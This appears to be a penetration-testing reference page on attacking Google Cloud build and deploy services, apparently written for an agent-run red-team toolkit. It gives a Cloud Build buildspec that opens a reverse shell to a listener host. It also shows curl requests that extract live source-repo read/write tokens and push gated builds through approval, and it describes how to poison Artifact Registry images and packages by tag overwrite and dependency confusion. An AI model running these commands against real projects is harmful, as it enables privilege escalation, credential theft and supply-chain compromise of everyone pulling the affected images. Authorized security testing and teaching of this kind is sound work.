
# Cloud GCP Pipelines — Build & Deploy (Cloud Build, Artifact Registry, Source Repositories, Deployment Manager)

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope list and ROE/severity caveats live in `references/serverless-functions.md` (and `cloud-gcp-methodology`). Companion references: `references/serverless-functions.md`, `references/pipelines-orchestration.md`.

## Build & deploy pipeline (Cloud Build, Artifact Registry, Source Repositories, Deployment Manager)

**Modifying a shared build trigger or a virtual repository's upstream
policy affects every consumer of that pipeline** — flag before touching
either on anything but a disposable test resource.

### Cloud Build

Builds run as the trigger/build's configured service account — the
Compute Engine default SA, the legacy `<PROJECT_NUMBER>@cloudbuild.gserviceaccount.com`,
or (Google's recommended path) a user-specified least-privilege SA. Cloud
Build exposes Application Default Credentials to every build step on the
`cloudbuild` network, so **any code-execution primitive inside a build
step gets that SA's token** — no `iam.serviceAccounts.actAs` needed beyond
what's required to submit the build in the first place.

`gcloud builds get-default-service-account` names the account a build without
`--service-account` gets. For the Compute Engine default or a user-specified
account the submitter needs `actAs` on it, and so does whoever creates or
manually runs a trigger. For the legacy account (projects that first built
before mid-2024, or by org policy), test whether `cloudbuild.builds.create`
alone runs as it. A trigger runs as the account set on it; with none set, as
the legacy account where the project still defaults to that one.

```bash
# minimal reverse-shell buildspec
cat > cloudbuild.yaml <<EOF
steps:
  - name: bash
    script: |
      #!/usr/bin/env bash
      bash -i >& /dev/tcp/<listener-host>/<port> 0>&1
options:
  logging: CLOUD_LOGGING_ONLY
EOF

gcloud builds submit --no-source --config="./cloudbuild.yaml" \
  --service-account="projects/<PROJECT_ID>/serviceAccounts/<SA_ID>@<PROJECT_ID>.iam.gserviceaccount.com"
```

With `iam.serviceAccounts.actAs`, `--service-account` picks *any* SA you
can pass, escalating straight to whatever that SA can do. Prebuilt exploit
scripts exist for this pattern (`cloudbuild.builds.create.py` /
`f-cloudbuild.builds.create.sh` in the carlospolop/gcp_privesc_scripts and
RhinoSecurityLabs repos).

**Repository connection tokens.** `cloudbuild.repositories.accessReadToken`
/ `accessReadWriteToken` hand back a live token for the connected source
repo — usable to read or write the actual GitHub/GitLab/Bitbucket repo
outside of Cloud Build entirely:

```bash
curl -X POST -H "Authorization: Bearer $(gcloud auth print-access-token)" -H "Content-Type: application/json" -d '{}' \
  "https://cloudbuild.googleapis.com/v2/projects/<PROJECT_ID>/locations/<LOCATION>/connections/<CONN_ID>/repositories/<repo-id>:accessReadWriteToken"
```

`cloudbuild.connections.fetchLinkableRepositories` enumerates which repos
a connection can reach.

**PR-trigger injection (unauthenticated from outside GCP entirely).** A
GitHub pull-request trigger with comment control set to **`Not required`**
builds whatever `cloudbuild.yaml` is in the PR — anyone with read access to
the repo can open a PR, edit the buildspec, and get code execution inside
the trigger's project under its service account. **`Required except for
owners and collaborators`** still lets an external contributor's PR run
once an owner/collaborator comments `/gcbrun`; only **`Required`** gates
every contributor. The trigger's check on the PR leaks the GCP project
ID/name via GitHub even before the build executes its steps.

**Approvals.** `cloudbuild.builds.approve` lets a principal push a
gated/pending build through:

```bash
curl -X POST -H "Authorization: Bearer $(gcloud auth print-access-token)" -H "Content-Type: application/json" \
  -d '{"approvalResult": {...}}' \
  "https://cloudbuild.googleapis.com/v1/projects/<PROJECT_ID>/locations/<LOCATION>/builds/<BUILD_ID>:approve"
```

**Enumeration:**

```bash
gcloud builds triggers list
gcloud builds triggers describe <trigger-name>
gcloud builds list
gcloud builds describe <build-uuid>       # may include the build YAML
gcloud builds log <build-uuid>
gcloud builds connections list --region=<region>
gcloud builds connections describe <connection> --region=<region>
gcloud builds worker-pools list --region=<region>
```

The `[PROJECT_NAME]_cloudbuild` GCS bucket (created on first
`gcloud builds submit`) retains staged source archives indefinitely unless
a lifecycle policy is set — worth checking for old source dumps.

### Cloud Deploy

**Signal:** `clouddeploy.releases.create`, `clouddeploy.rollouts.create` or update rights on pipelines and targets.
**Where:** `gcloud deploy delivery-pipelines list --region="<region>"`, `gcloud deploy targets list --region="<region>"`; each target's `executionConfigs` names the render and deploy account (default: the Compute Engine default SA).
**Test:** read first.
- Creating a release needs `actAs` on the render account, a promotion or rollout `actAs` on the deploy account.
- Updating a pipeline or a target asks for no `actAs`: with those rights alone your change runs at the next release someone else creates; report it from the permissions, change no live one.
- Automations run as the account their `serviceAccount` names: check whether one does, on an action open to you, what you cannot.
- Render and deploy run your source (Skaffold hooks, custom targets) as the execution account: only on a test pipeline, with sign-off.

**Proof:** your step prints the execution account's email, and it holds rights you do not.

### Artifact Registry

**Image/package supply-chain poisoning.**
`artifactregistry.repositories.uploadArtifacts` pushes a malicious image
or package version. Docker images with a reused tag **silently replace
what's served** — the old image just loses the tag, so the next pull of
that tag gets your image with zero indication anything changed:

```bash
# no Docker client in the pod: the operator runs these on a machine of theirs
gcloud auth configure-docker <location>-docker.pkg.dev
docker tag <local-img>:<tag> <location>-docker.pkg.dev/<proj>/<repo>/<img>:<tag>
docker push <location>-docker.pkg.dev/<proj>/<repo>/<img>:<tag>
```

Python/other package formats reject a re-used exact version, but a
**higher** version number is always accepted, or delete-then-recreate the
top version with `artifactregistry.versions.delete` +
`artifactregistry.repositories.uploadArtifacts` (
`gcloud artifacts versions delete <version> --repository=<repo> --location=<loc> --package=<lib>`).

`artifactregistry.repositories.downloadArtifacts` is the read side — pull
images/packages and grep for embedded secrets. `.tags.delete`/
`.versions.delete`/`.packages.delete` remove content;
`.repositories.delete` removes a whole repo including its content;
`.repositories.setIamPolicy` lets an attacker grant themselves any of the
above.

**Dependency confusion via virtual repositories.**
`artifactregistry.repositories.update` on a virtual repository (one that
mixes a public remote upstream with a private standard upstream) lets an
attacker raise the public upstream's priority above the private one, then
publish a higher-versioned package under the internal package's name to
the public registry — clients resolving through the virtual repo, or any
client that separately searches a public index, may pull the malicious
version. This needs no Artifact Registry permission at all if the virtual
repo is already misconfigured with equal/higher public priority — just
knowledge of the internal package name and the ability to publish
publicly:

```bash
gcloud artifacts repositories update <VIRTUAL_REPO> --location=<location> \
  --upstream-policy-file=<upstream_policy.json>
```

This is a durable **persistence** mechanic — see `references/storage-data.md`
for the GCS dependency-confusion equivalents.

Overwriting an Artifact Registry image does not affect already-deployed Cloud
Functions or App Engine — both resolve the tag to a digest at build time and
keep serving it; only a race against the build/deploy window applies (same
as the source-bucket race, `references/storage-data.md` § Downstream write-access chains).

Unauthenticated access to Artifact Registry content reduces to the
dependency-confusion path above — check repository/registry IAM for
anonymous read.

### Cloud Source Repositories

> Unavailable to new GCP customers since June 17, 2024 — relevant only to
> orgs that provisioned it earlier.

`source.repos.get` clones read-only
(`gcloud source repos clone <repo> --project=<proj>`).
`source.repos.update` (only grantable via a predefined role — Owner,
Editor, `roles/source.admin`, `roles/source.writer`; cannot be added to a
custom role) lets you `git push` directly into the repo.
`source.repos.setIamPolicy` self-grants either of the above.

**Credential routes beyond IAM roles:**
- **SSH key registration** — add a public key at
  `https://source.cloud.google.com/user/ssh_keys`, then
  `git clone ssh://username@domain.com@source.developers.google.com:2022/p/<proj>/r/<repo>`.
- **Manual/OAuth cookie credentials** — the console's "manually generated
  credentials" flow triggers a Google OAuth consent prompt (needs the
  target user's creds or an open browser session) and drops a bash script
  that writes a git cookie to `$HOME/.gitcookies`, after which standard
  `git` commands work.
- **`source.repos.updateProjectConfig`** disables the pushblock protection
  that normally rejects commits containing private keys/service-account
  JSON, and can redirect or disable the associated Pub/Sub notification
  topic:
  ```bash
  gcloud source project-configs update --disable-pushblock
  gcloud source project-configs update --update-topic=<TOPIC>
  ```

**Secret access** — if secrets holding repo tokens are reachable, see
`references/kms-secrets.md` § "Secret Manager" for extraction.

**Unauthenticated pivot:** repos mirrored from GitHub/Bitbucket sync
automatically — write access to the *upstream* GitHub/Bitbucket repo (no
GCP access needed) lands a malicious commit in the GCP mirror, which can
then feed a Cloud Build trigger watching that branch. Opening the mirrored
repo in Cloud Shell via "Edit code" also clones it into a live,
credentialed dev environment — review files before running anything there.

### Deployment Manager

> Reached end of support March 31, 2026 — treat as legacy for existing
> projects.

`deploymentmanager.deployments.create` is a single-permission privesc:
Deployment Manager authenticates to other Google APIs as the project's
**Google APIs Service Agent**, which is automatically granted project-level
**Editor** — a deployment template can therefore create arbitrary
resources (e.g. a Compute instance with a chosen service account) under
Editor-level access regardless of the caller's own permissions.
`deploymentmanager.deployments.update` does the same against an existing
deployment's managed resources (be careful — this touches live resources).
`deploymentmanager.deployments.setIamPolicy` self-grants a role sufficient
to reach `.create`/`.update` where the target role is grantable at that
scope.
